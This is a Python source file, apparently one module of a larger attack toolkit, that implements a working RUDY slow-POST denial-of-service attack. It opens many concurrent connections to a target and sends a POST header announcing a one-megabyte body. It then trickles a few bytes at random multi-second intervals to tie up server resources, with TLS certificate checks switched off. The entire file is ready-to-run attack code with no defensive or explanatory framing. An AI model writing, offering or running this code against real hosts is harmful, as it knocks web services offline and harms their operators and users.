# methods/rudy.py
import asyncio
import random
import ssl
import time
import urllib.parse


async def _worker(host, port, duration, stats, use_ssl=False):
    end = time.time() + duration

    ssl_ctx = None
    if use_ssl:
        ssl_ctx = ssl.create_default_context()
        ssl_ctx.check_hostname = False
        ssl_ctx.verify_mode = ssl.CERT_NONE

    while time.time() < end:
        writer = None

        try:
            reader, writer = await asyncio.open_connection(
                host, port, ssl=ssl_ctx
            )

            writer.write(
                f"POST / HTTP/1.1\r\n"
                f"Host: {host}\r\n"
                f"Content-Length: 1000000\r\n\r\n".encode()
            )

            for _ in range(100):
                writer.write(b"a" * random.randint(1, 10))
                await writer.drain()
                await asyncio.sleep(random.uniform(1, 3))

        except Exception:
            stats.hit(ok=False)
            await asyncio.sleep(1)

        finally:
            if writer is not None:
                try:
                    writer.close()
                    await writer.wait_closed()
                except Exception:
                    pass


async def rudy(target, port, duration, connections, stats):
    if "://" in target:
        host = urllib.parse.urlparse(target).hostname
    else:
        host = target

    port = int(port) if port else 80
    use_ssl = port == 443

    tasks = [
        asyncio.create_task(
            _worker(host, port, duration, stats, use_ssl)
        )
        for _ in range(connections)
    ]
    await asyncio.gather(*tasks)